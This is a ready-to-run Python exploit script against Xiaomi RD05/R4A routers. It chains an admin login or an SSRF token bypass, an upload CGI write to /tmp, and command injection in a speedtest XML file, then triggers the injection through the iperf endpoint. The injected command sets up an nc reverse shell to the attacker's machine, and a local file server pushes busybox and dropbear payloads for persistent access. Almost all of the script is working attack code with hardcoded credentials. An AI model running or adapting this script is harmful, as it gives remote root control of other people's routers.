#!/usr/bin/env python3
"""Xiaomi RD05/R4A luci RCE: login -> SSRF token -> upload CGI write -> speedtest XML injection -> reverse shell.
Set GW, MYIP, KEY, DEVID, PWD at top. Run on the LAN segment the router is on.
"""
import hashlib,time,random,urllib.parse,json,sys,socket,socketserver,threading,subprocess,os

GW="192.168.31.1"; MYIP="192.168.31.120"
KEY="a2ffa5c9be07488bbb04a3a47d3c5f6a"; DEVID="30:e3:a4:7a:12:dc"; PWD="486486486"
TOOLS=os.path.dirname(os.path.abspath(__file__))
sha=lambda s:hashlib.sha256(s.encode()).hexdigest()

def rawhttp(port,path,host="localhost",data=None,timeout=12):
    for attempt in range(4):
        try:
            s=socket.socket(); s.settimeout(timeout); s.connect((GW,port))
            req=("POST " if data else "GET ")+path+" HTTP/1.1\r\nHost: "+host+"\r\nUser-Agent: Mozilla/5.0\r\n"
            if data: req+="Content-Type: application/x-www-form-urlencoded\r\nContent-Length: %d\r\n\r\n"%len(data)
            else: req+="\r\n"
            req+="Connection: close\r\n"
            s.sendall(req.encode()+(data or b""))
            buf=b""
            while True:
                c=s.recv(65536)
                if not c: break
                buf+=c
            s.close(); break
        except Exception:
            try: s.close()
            except Exception: pass
            if attempt==3: return b"TIMEOUT",b""
            time.sleep(1)
    head,body=buf.split(b"\r\n\r\n",1) if b"\r\n\r\n" in buf else (buf,b"")
    out=b""; i=0
    while i<len(body):
        j=body.find(b"\r\n",i)
        if j<0: break
        try: sz=int(body[i:j].strip(),16)
        except: break
        if sz==0: break
        out+=body[j+2:j+2+sz]; i=j+2+sz+2
    return head.split(b"\r\n")[0],(out or body)

# 1. login (retry, FCGI backend is flaky on 128MB routers)
tok=None
for i in range(15):
    nonce="_".join(["0",DEVID,str(int(time.time())),str(random.randint(0,9999))])
    oldpwd=sha(nonce+sha(PWD+KEY))
    data=urllib.parse.urlencode({"username":"admin","password":oldpwd,"logtype":"2","nonce":nonce}).encode()
    st,body=rawhttp(80,"/cgi-bin/luci/api/xqsystem/login",data=data,timeout=10)
    try:
        tok=json.loads(body.decode()).get("token")
        if tok: break
    except Exception: pass
    time.sleep(1.5)
print("[1] login token=%s"%tok)

# 2. SSRF renew_token fallback if login failed
if not tok:
    for i in range(10):
        st,b=rawhttp(80,"/cgi-bin/luci/api/xqsystem/renew_token?ip=127.0.0.1")
        try:
            tok=json.loads(b.decode()).get("token")
            if tok: break
        except Exception: pass
        time.sleep(1.2)
    print("[2] SSRF token=%s"%tok)
if not tok: sys.exit(1)

# 3. upload CGI: write speedtest_urls.xml + script.sh to /tmp
xml=('<?xml version="1.0"?>\n<root>\n'
     '\t<class type="1"><item url="http://%s -q -O /dev/null"/></class>\n'
     '\t<class type="2"><item url="http://%s -q -O /dev/null;rm -f /tmp/pp;mkfifo /tmp/pp;((nc %s 4444 >/tmp/pp | /bin/sh -i 2>&1)>/tmp/pp &);exit;wget http://%s "/></class>\n'
     '\t<class type="3"><item uploadurl="http://www.taobao.com/"/></class>\n</root>\n')%(MYIP,MYIP,MYIP,MYIP)
script=open(os.path.join(TOOLS,"dropbear_payload.sh"),"rb").read().replace(b"\r\n",b"\n")
xf="/tmp/_x.xml"; open(xf,"w",newline="\n").write(xml)
sff="/tmp/_s.sh"; open(sff,"wb").write(script)

def upload_cgi(target,filerename,bodyfile):
    url="http://%s:80/cgi-bin/upload?target=%s&file_rename=%s&backupType=x"%(GW,urllib.parse.quote(target),urllib.parse.quote(filerename))
    cp=subprocess.run(["curl","-s","-X","POST","-F","file=@%s"%bodyfile,
        "-H","User-Agent: Mozilla/5.0","-H","Referer: http://%s/cgi-bin/luci/web"%GW,url],capture_output=True,timeout=30)
    return cp.stdout[:120].decode("utf-8","replace")

print("[3] upload xml:",upload_cgi("/tmp","speedtest_urls.xml",xf))
print("[3] upload sh:",upload_cgi("/tmp","script.sh",sff))

# 4. TCP file server for busybox+dropbear
class FH(socketserver.StreamRequestHandler):
    def handle(self):
        fn=self.rfile.readline().strip().decode()
        print("[tcpfs] %s from %s"%(fn,self.client_address[0]))
        with open(os.path.join(TOOLS,fn),"rb") as f: self.wfile.write(f.read())
srv=socketserver.ThreadingTCPServer(("",0),FH); PORT=srv.server_address[1]
threading.Thread(target=srv.serve_forever,daemon=True).start()
print("[4] tcpfs port",PORT)

# 5. trigger iperf -> download_speedtest -> wget injection -> nc reverse shell
for i in range(6):
    st,b=rawhttp(80,"/cgi-bin/luci/;stok=%s/api/misystem/iperf"%tok)
    sys.stdout.write("[5] iperf#%d %s %s\n"%(i,st,b[:30]))
    time.sleep(1.5)

# 6. wait for reverse shell / telnet / ssh
time.sleep(10)
for p,name in [(22,"ssh"),(23,"telnet"),(21,"ftp")]:
    s=socket.socket(); s.settimeout(4)
    try:
        s.connect((GW,p)); ban=s.recv(60); print("[OK] %s/%d %r"%(name,p,ban[:50]))
    except Exception as e: print("[--] %s/%d %s"%(name,p,e))
    finally: s.close()
